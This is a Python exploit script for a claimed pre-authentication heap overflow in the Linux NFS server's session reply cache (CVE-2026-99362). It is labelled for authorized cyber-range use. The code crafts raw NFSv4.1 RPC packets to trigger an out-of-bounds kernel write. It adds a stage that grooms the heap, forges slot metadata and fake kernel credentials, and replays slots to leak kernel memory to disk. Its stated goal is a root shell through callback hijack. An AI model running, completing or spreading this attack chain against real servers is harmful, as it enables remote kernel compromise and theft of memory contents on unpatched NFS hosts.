#!/usr/bin/env python3
"""
PoC trigger for CVE-2026-99362 (NFS2ROOT) -- authorized cyberrange use ONLY.

Pre-auth heap overflow in Linux nfsd's reply cache (present since 3.16).
This PoC triggers the OOB write; it must contain the exploit chain
(leak / arbitrary free / callback hijack) that turns it into a shell but still WIP.

Mechanism (from upstream fix 5d5a72e965c8):
  1. EXCHANGE_ID            -> clientid
  2. CREATE_SESSION with ca_maxresponsesize_cached negotiated down to the
     server minimum -> nfsd4_alloc_slot() gives slots a zero-length sl_data[]
  3. nfsd4_sequence() narrows the reply buffer to that limit, then a
     SEQUENCE-only COMPOUND with a tag padded so the buffer fills right
     after the SEQUENCE opcode: the encoder quits without setting an error,
     the COMPOUND is treated as successful and the whole reply (RPC header,
     tag included) is cached into the zero-length slot -> OOB write.

Run with the target's console on `dmesg -wH`:
  KASAN: slab-out-of-bounds in read_bytes_from_xdr_buf / nfsd4_sequence_done
is the expected signature. On a non-KASAN kernel the write is silent; the
brute sweep below still corrupts slot state, so expect nfsd errors/oops.

The zero-length slot is negotiated on the FORWARD channel: nfsd4_sequence()
reads session->se_fchannel.maxresp_cached. `id` is meant to run from the
exploit's own code execution (leak -> corrupt -> callback hijack), not from
ssh, so there is deliberately no --remote-cmd path here.

Usage: ./nfs2root_poc.py <host> [port] [--cached 80] [--slots 1]
"""
import argparse
import os
import random
import socket
import struct
import sys

OP_EXCHANGE_ID, OP_CREATE_SESSION, OP_SEQUENCE = 42, 43, 53

def p32(x): return struct.pack(">I", x & 0xFFFFFFFF)
def p64(x): return struct.pack(">Q", x)
def opaque(b): return p32(len(b)) + b + b"\x00" * ((4 - len(b) % 4) % 4)

AUTH_NULL, AUTH_UNIX = 0, 1

def rpc(xid, body, flavor=AUTH_UNIX):
    if flavor == AUTH_NULL:
        # AUTH_NULL also means rq_auth_slack == 0: the reply buffer can be
        # narrowed to exactly ca_maxresponsesize_cached, no 4-byte slack.
        cred = p32(AUTH_NULL) + p32(0)
    else:
        cred_body = p32(0) + opaque(b"poc") + p32(0) + p32(0) + p32(0)
        cred = p32(AUTH_UNIX) + p32(len(cred_body)) + cred_body
    return p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1) \
        + cred + p32(0) + p32(0) + body

# COMPOUND4args is: tag<>, minorversion, argarray<>. Tag first, then the
# minor version -- swapping them makes every compound parse as garbage and
# the server answers NFS4ERR_MINOR_VERS_MISMATCH.
def compound(tag, ops, minor=1):
    return opaque(tag) + p32(minor) + p32(len(ops)) + b"".join(ops)

# fore_channel_attrs / back_channel_attrs: headerpadsize, maxrequestsize,
# maxresponsesize, maxresponsesize_cached, maxoperations, maxrequests,
# then rdma_ird<1> (an empty array for a TCP transport).
def chan(cached, slots=1):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached)
            + p32(16) + p32(slots) + p32(0))

def exchange_id(owner=None):
    # A fresh owner id per run avoids colliding with clients/sessions left by
    # previous runs, which otherwise make CREATE_SESSION seq-misorder. A long
    # owner id (65..96 bytes) also makes nfsd kmalloc() the client name from
    # kmalloc-96, which is how the leak stage grooms the slot's cache.
    if owner is None:
        owner = b"nfs2root-" + os.urandom(8).hex().encode()
    return p32(OP_EXCHANGE_ID) + p64(random.getrandbits(64)) \
        + opaque(owner) + p32(0) + p32(0) + p32(0)

# csa_cb_program and csa_sec_parms are required: one AUTH_NONE callback
# sec_parm is { cb_secflavor = AUTH_NONE }, nothing after it. The cached
# reply limit that matters is the FORWARD channel's: nfsd4_sequence() reads
# se_fchannel.maxresp_cached, so putting the tiny value on the back channel
# (which nfsd forces to 0 anyway) never reaches the vulnerable path.
def create_session(clientid, seq, cached, slots=1):
    return p32(OP_CREATE_SESSION) + p64(clientid) + p32(seq) + p32(0) \
        + chan(cached, slots) + chan(0, 1) + p32(0) + p32(1) + p32(0)

def sequence(sid, seqid, cachethis=1, slotid=0):
    return (p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slotid)
            + p32(0) + p32(cachethis))

def frag(x): return p32(0x80000000 | len(x)) + x

def recv_reply(s, xid):
    """Read one RPC reply and return the NFS body: status, tag, results.

    Returns None if the answer is not an accepted RPC reply for this xid.
    """
    data = b""
    while True:
        hdr = s.recv(4)
        if len(hdr) < 4: return None
        n = struct.unpack(">I", hdr)[0]
        last, n = bool(n & 0x80000000), n & 0x7FFFFFFF
        chunk = b""
        while len(chunk) < n:
            part = s.recv(n - len(chunk))
            if not part: return None
            chunk += part
        data += chunk
        if last: break
    if len(data) < 24 or data[:4] != p32(xid) or data[4:8] != p32(1):
        return None
    if data[8:12] != p32(0):          # reply_stat != MSG_ACCEPTED
        return None
    vlen = struct.unpack(">I", data[16:20])[0]
    off = 20 + ((vlen + 3) // 4) * 4
    if off + 4 > len(data):
        return None
    accept_stat = struct.unpack(">I", data[off:off + 4])[0]
    if accept_stat != 0:              # not RPC_SUCCESS
        return None
    body = data[off + 4:]
    if len(body) < 4:
        return None
    return body

def parse_ops(res):
    """Parse COMPOUND4res into (nfs_status, [(opnum, status, extra), ...])."""
    if res is None or len(res) < 4:
        return None, []
    status = struct.unpack(">I", res[0:4])[0]
    if status != 0:
        return status, []
    off = 4
    if off + 4 > len(res):
        return status, []
    taglen = struct.unpack(">I", res[off:off+4])[0]; off += 4
    off += taglen + ((4 - taglen % 4) % 4)
    if off + 4 > len(res):
        return status, []
    nres = struct.unpack(">I", res[off:off+4])[0]; off += 4
    out = []
    for _ in range(nres):
        # A truncated reply is the expected trigger signature: the encoder
        # stopped after the opcode, before the status word.
        if off + 8 > len(res):
            break
        opnum, op_status = struct.unpack(">II", res[off:off+8]); off += 8
        extra = None
        if opnum == OP_EXCHANGE_ID and off + 8 <= len(res):
            extra = struct.unpack(">Q", res[off:off+8])[0]; off += 8
        elif opnum == OP_CREATE_SESSION:
            sid = res[off:off+16]
            extra = sid
            off += 16
        elif opnum == OP_SEQUENCE:
            off += 24
        out.append((opnum, op_status, extra))
    return status, out

def attempt(host, port, cached, tag_len, slots=1):
    """One EXCHANGE_ID -> CREATE_SESSION -> SEQUENCE probe.

    Returns (verdict, message) where verdict is None for "nothing seen",
    ``"hit"`` when the server accepted the zero-length cached reply, or
    ``"suspect"`` when the connection died on the trigger (the OOB write
    landed but killed the reply, or the kernel oopsed).
    """
    xid = random.getrandbits(32) & 0xFFFF0000
    s = socket.create_connection((host, port), timeout=5)
    s.settimeout(5)
    try:
        s.sendall(frag(rpc(xid + 1, compound(b"eid", [exchange_id()]))))
        res = recv_reply(s, xid + 1)
        if res is None:
            return None, "EXCHANGE_ID: no reply"
        status, ops = parse_ops(res)
        clientid = ops[0][2] if len(ops) == 1 and ops[0][1] == 0 else None
        if clientid is None:
            return None, f"EXCHANGE_ID rejected: nfs_status={status} ops={ops}"

        s.sendall(frag(rpc(xid + 2, compound(b"cs",
                   [create_session(clientid, 1, cached, slots)]))))
        res = recv_reply(s, xid + 2)
        if res is None:
            return None, "CREATE_SESSION: no reply"
        status, ops = parse_ops(res)
        sid = ops[0][2] if len(ops) == 1 and ops[0][1] == 0 else None
        if sid is None:
            return None, f"CREATE_SESSION rejected: nfs_status={status} ops={ops}"

        tag = b"A" * tag_len
        # CREATE_SESSION's csa_sequence is 1, and the first SEQUENCE that
        # follows reuses that same id; 2 is NFS4ERR_SEQ_MISORDERED.
        s.sendall(frag(rpc(xid + 3, compound(tag, [sequence(sid, 1, 1)]))))
        try:
            res = recv_reply(s, xid + 3)
        except (socket.timeout, ConnectionError, OSError) as exc:
            return "suspect", (f"connection died on trigger ({exc!r}) -- "
                               f"check dmesg on {host} for nfsd oops/KASAN")
        if res is None:
            # A dropped or undecodable answer right after the padded SEQUENCE
            # is the signature of the write: the encoder had no room left.
            return "suspect", (f"malformed/absent SEQUENCE reply (tag_len={tag_len}, "
                               f"cached={cached}) -- check dmesg on {host} for OOB write")
        status, ops = parse_ops(res)
        # A well-formed reply echoes the tag and carries the SEQUENCE result.
        # If the tag came back whole with nfs_ok, the narrowing did not happen.
        expected = 4 + 4 + ((tag_len + 3) // 4) * 4 + 4 + 8
        if status == 0 and len(res) >= expected and ops and ops[-1][1] == 0:
            return None, f"no trigger: SEQUENCE answered normally (reply_len={len(res)})"
        return "hit", (f"ops={ops} nfs_status={status} reply_len={len(res)} (tag_len={tag_len}, "
                       f"cached={cached}) -- check dmesg for OOB write")
    finally:
        s.close()


def _u32(buf, off):
    return struct.unpack(">I", buf[off:off + 4])[0]

def parse_create_session(res):
    """Pull the sessionid and granted forward-channel attrs out of a
    CREATE_SESSION reply (the numbers nfsd actually accepted)."""
    if res is None or len(res) < 8:
        return None
    if _u32(res, 0) != 0:
        return None
    off = 4
    taglen = _u32(res, off); off += 4
    off += taglen + ((4 - taglen % 4) % 4)
    nres = _u32(res, off); off += 4
    if nres < 1 or off + 8 > len(res):
        return None
    opnum, opst = _u32(res, off), _u32(res, off + 4); off += 8
    if opnum != OP_CREATE_SESSION or opst != 0 or off + 16 + 8 + 28 > len(res):
        return None
    sid = res[off:off + 16]; off += 16
    seq, flags = _u32(res, off), _u32(res, off + 4); off += 8
    fore = [_u32(res, off + 4 * i) for i in range(6)]
    return {
        "sid": sid, "seq": seq, "flags": flags,
        "maxreq": fore[1], "maxresp": fore[2], "cached": fore[3],
        "maxops": fore[4], "maxreqs": fore[5],
    }


INIT_GROUPS = 0xffffffff826526e8  # vmlinux 5.10.0-34, _text = 0xffffffff81000000

def build_corrupt_tag(datalen, tag_len=64, group_info=None):
    """Tag bytes that, once written into the neighbouring slot (sizeof(slot)
    == 72, kmalloc-96, M == 100), turn it into a cached reply with an
    attacker-chosen sl_datalen. sl_data[] is at offset 71, so the copy lands
    one byte earlier than the struct size suggests:
       neighbour+8..63  (sl_cred)     <- tag[1..56]  zero => matches AUTH_NULL
       neighbour+64     (sl_datalen)  <- tag[57..60] little-endian
       neighbour+68     (sl_opcnt)    <- tag[61..62]
       neighbour+70     (sl_flags)    <- tag[63] CACHETHIS|INITIALIZED|CACHED
    neighbour+4 (sl_status) becomes (taglen << 8), harmlessly non-zero."""
    if tag_len < 64:
        raise ValueError("tag must be at least 64 bytes")
    if group_info is None:
        raise ValueError("need the target's KASLR slide (--slide) or --init-groups")
    # DWARF (checked against nfsd.ko 5.10.0-34): sizeof(struct nfsd4_slot)=72
    # but the flexible sl_data[] sits at offset 71, after sl_flags. The copy
    # starts there, so neighbour offset X maps to payload X+25 and tag X-7:
    #   sl_cred   8..63  <- tag[1..56]
    #   sl_datalen 64    <- tag[57..60]
    #   sl_opcnt   68    <- tag[61..62]
    #   sl_flags   70    <- tag[63]
    tag = bytearray(tag_len)
    # AUTH_NULL credentials, as produced by svcauth_null_accept()
    # (net/sunrpc/svcauth_null.c): uid/gid = -1, cr_flavor = AUTH_NULL and
    # cr_group_info = groups_alloc(0), i.e. a real group_info with
    # ngroups == 0. same_creds() dereferences cr_group_info unconditionally
    # (groups_equal() reads g1->ngroups at +4), so a NULL pointer faults.
    # Pointing it at the kernel's init_groups works: it is a regular
    # group_info whose ngroups is 0, and it is not freed.
    struct.pack_into("<I", tag, 1, 0xFFFFFFFF)   # cr_uid
    struct.pack_into("<I", tag, 5, 0xFFFFFFFF)   # cr_gid
    struct.pack_into("<Q", tag, 9, group_info)   # cr_group_info
    struct.pack_into("<I", tag, 57, datalen)
    struct.pack_into("<H", tag, 61, 1)
    tag[63] = 0x02 | 0x04 | 0x08
    return bytes(tag)


def dump_leak(blob, out_path=None):
    ptrs = []
    for i in range(0, len(blob) - 7, 8):
        v = int.from_bytes(blob[i:i + 8], "little")
        if 0xFFFF800000000000 <= v <= 0xFFFFFFFFFFFFFFFF:
            ptrs.append((i, v))
    # The blob starts at the neighbour's sl_data, so pointer fields are not
    # 8-byte aligned relative to the blob: scan every offset too.
    for i in range(len(blob) - 7):
        v = int.from_bytes(blob[i:i + 8], "little")
        if 0xFFFF800000000000 <= v <= 0xFFFFFFFFFFFFFFFF and (i % 8):
            ptrs.append((i, v))
    nz = [i for i, b in enumerate(blob) if b][:16]
    print(f"[*] leak: {len(blob)} bytes, {len(ptrs)} kernel-looking pointers, "
          f"first non-zero offsets {nz}")
    for i, v in ptrs[:20]:
        print(f"    +0x{i:04x}  {v:#018x}")
    if out_path:
        with open(out_path, "wb") as fh:
            fh.write(blob)
        print(f"[*] raw leak written to {out_path}")
    return ptrs


def leak_stage(host, port, cached=100, slots=32, nsessions=1,
               datalen=3840, tag_len=64, timeout=10.0,
               spray=0, triggers=8, scan_all=False, group_info=None):
    """Stage 1 of the chain: overflow slots, then replay their neighbours with
    a forged sl_datalen to read kernel heap back over tcp/2049.

    With --spray N, N clients are created with an 80-byte owner id (kmalloc-96)
    and each gets a session of `slots` slots. Later allocations fill the free
    objects of the slabs used by the first sessions, so the neighbours of the
    slots we trigger are allocated objects (slots or client names), never free
    ones whose SLUB freelist pointer we'd poison.
    """
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.settimeout(timeout)
    flavor = AUTH_NULL
    counter = [random.getrandbits(31) & 0x7FF00000]

    def call(body):
        counter[0] += 1
        xid = counter[0]
        sock.sendall(frag(rpc(xid, body, flavor)))
        return xid, recv_reply(sock, xid)

    try:
        sessions = []
        nonce = os.urandom(3).hex()
        if spray:
            for k in range(spray):
                owner = f"nfs2root-{nonce}-{k:06d}-".encode().ljust(80, b"x")
                _x, res = call(compound(b"eid", [exchange_id(owner)]))
                status, ops = parse_ops(res)
                if not ops or ops[0][1] != 0:
                    print(f"[!] EXCHANGE_ID spray {k} failed: nfs_status={status}")
                    return None
                clientid = ops[0][2]
                _x, res = call(compound(b"cs", [create_session(clientid, 1, cached, slots)]))
                info = parse_create_session(res)
                if not info:
                    print(f"[!] CREATE_SESSION spray {k} rejected")
                    return None
                sessions.append(info)
                if (k + 1) % 8 == 0:
                    print(f"[*] sprayed {k + 1}/{spray} clients "
                          f"({(k + 1) * info['maxreqs']} slots)")
        else:
            _x, res = call(compound(b"eid", [exchange_id()]))
            status, ops = parse_ops(res)
            if not ops or ops[0][1] != 0:
                print(f"[!] EXCHANGE_ID failed: nfs_status={status} ops={ops}")
                return None
            clientid = ops[0][2]
            for k in range(nsessions):
                _x, res = call(compound(b"cs", [create_session(clientid, k + 1, cached, slots)]))
                info = parse_create_session(res)
                if not info:
                    print(f"[!] CREATE_SESSION #{k} rejected")
                    return None
                sessions.append(info)

        total = sum(min(s["maxreqs"], slots) for s in sessions)
        print(f"[*] {len(sessions)} session(s), {total} slots, cached={cached}")

        tag = build_corrupt_tag(datalen, tag_len, group_info)
        trig = {}
        for si in range(min(triggers, len(sessions))):
            txid, tr = call(compound(tag, [sequence(sessions[si]["sid"], 1, 1, 0)]))
            if tr is None:
                print(f"[!] trigger session {si} got no reply")
                return None
            trig[txid] = tr
            print(f"[*] trigger session {si}: reply {len(tr)} bytes, "
                  f"status/ops {parse_ops(tr)}")
        scan_idx = (range(len(sessions)) if scan_all
                    else range(min(triggers, len(sessions))))
        print(f"[*] {len(trig)} trigger(s) sent, scanning "
              f"{sum(min(sessions[i]['maxreqs'], slots) for i in scan_idx)} slots")

        statuses = {}
        for si in scan_idx:
            sess = sessions[si]
            n = min(sess["maxreqs"], slots)
            print(f"[*] scan session {si}", flush=True)
            for j in range(n):
                _x, rr = call(compound(b"", [sequence(sess["sid"], 0, 1, j)]))
                if rr is None:
                    print(f"[!] replay session {si} slot {j} got no reply")
                    return None
                st, _ops = parse_ops(rr)
                statuses[st] = statuses.get(st, 0) + 1
                if len(rr) <= 512:
                    continue
                # The cached data is appended at the end of the replay reply.
                # Its first bytes are the neighbour's sl_data, i.e. the last
                # four bytes of the trigger copy: numres == 1.
                leaked = rr[-datalen:] if len(rr) >= datalen else rr[56:]
                print(f"[+] session {si} slot {j}: replay {len(rr)} bytes, "
                      f"cached blob {len(leaked)} bytes, "
                      f"head={leaked[:8].hex()}")
                with open("temp/nfs2root-replay.bin", "wb") as fh:
                    fh.write(rr)
                dump_leak(leaked, "temp/nfs2root-leak.bin")
                return leaked
        print(f"[*] no corrupted neighbouring slot found this run "
              f"(replay statuses: {statuses})")
        return None
    finally:
        sock.close()


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="CVE-2026-99362 (NFS2ROOT) trigger, authorized cyberrange use only.")
    parser.add_argument("host",
                        help="target NFS server")
    parser.add_argument("port", nargs="?", type=int, default=2049, help="nfsd port (default 2049)")
    parser.add_argument("--cached", type=int, action="append",
                        help="forward-channel ca_maxresponsesize_cached to try "
                             "(default 80; repeatable)")
    parser.add_argument("--slots", type=int, default=1,
                        help="forward-channel ca_maxrequests, i.e. slots per session (default 1)")
    parser.add_argument("--leak", action="store_true",
                        help="stage 1: overflow slot 0, then replay the neighbouring slot "
                             "with a forged sl_datalen to read kernel heap back")
    parser.add_argument("--nsessions", type=int, default=1,
                        help="sessions to spray before leaking (default 1)")
    parser.add_argument("--datalen", type=int, default=3840,
                        help="forged sl_datalen for the leak read (default 3840)")
    parser.add_argument("--tag-len", type=int, default=64,
                        help="crafted trigger tag length (default 64)")
    parser.add_argument("--spray", type=int, default=0,
                        help="clients to spray with an 80-byte name (kmalloc-96) "
                             "before triggering; each owns a session of --slots slots")
    parser.add_argument("--triggers", type=int, default=8,
                        help="how many early sessions get a trigger (default 8)")
    parser.add_argument("--scan-all", action="store_true",
                        help="scan every sprayed session, not only the triggered ones "
                             "(slower and more likely to hit a poisoned freelist)")
    parser.add_argument("--slide", type=lambda s: int(s, 0), default=None,
                        help="target KASLR slide (e.g. 0x1a800000); "
                             f"init_groups = {INIT_GROUPS:#x} + slide")
    parser.add_argument("--init-groups", type=lambda s: int(s, 0), default=None,
                        help="absolute address of the target's init_groups "
                             "(overrides --slide)")
    args = parser.parse_args(argv)

    if args.leak:
        group_info = args.init_groups
        if group_info is None and args.slide is not None:
            group_info = INIT_GROUPS + args.slide
        if group_info is None:
            print("[!] the leak stage needs the target's KASLR slide: pass --slide or "
                  "--init-groups (as root: grep ' init_groups$' /proc/kallsyms)")
            return 2
        cached = args.cached[0] if args.cached else 100
        leak_stage(args.host, args.port, cached=cached, slots=args.slots,
                   nsessions=args.nsessions, datalen=args.datalen,
                   tag_len=args.tag_len, spray=args.spray, triggers=args.triggers,
                   scan_all=args.scan_all, group_info=group_info)
        return 0

    cached_opts = args.cached or [80]
    print(f"[*] target {args.host}:{args.port} (fore maxresp_cached={cached_opts}, slots={args.slots})")
    hits = []
    for cached in cached_opts:
        # nfsd4_sequence() narrows the reply buffer to maxresp_cached and the
        # COMPOUND tag is what fills it. The encoder must fit the opcode but
        # not the following status word, so the padded tag length has to be
        # maxresp_cached - (24 RPC + 12 COMPOUND + 4 opcode) = cached - 40.
        for tag_len in range(0, max(0, cached) + 1, 4):
            try:
                verdict, msg = attempt(args.host, args.port, cached, tag_len, args.slots)
            except (socket.timeout, ConnectionResetError, BrokenPipeError, OSError) as e:
                print(f"[cached={cached:>4} tag={tag_len:>4}] socket error: {e!r} "
                      f"-- if dmesg on {args.host} shows an nfsd oops/KASAN here, trigger landed")
                continue
            print(f"[cached={cached:>4} tag={tag_len:>4}] {msg}")
            if verdict:
                hits.append({"verdict": verdict, "cached": cached, "tag_len": tag_len})

    print(f"\n[*] candidate hits (cached, tag_len, verdict): "
          f"{[(h['cached'], h['tag_len'], h['verdict']) for h in hits]}")
    print("[*] check dmesg on the target for slab-out-of-bounds / nfsd4_sequence_done")

    if hits:
        print("[*] zero-slot path reached. The next stages need the target's kernel\n"
              "    image: exact sizeof(struct nfsd4_slot) -> kmalloc cache, svc_cred\n"
              "    layout, and KASLR/gadget addresses, before leaking and hijacking\n"
              "    a callback to run id. Send `uname -r` + vmlinux/System.map.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
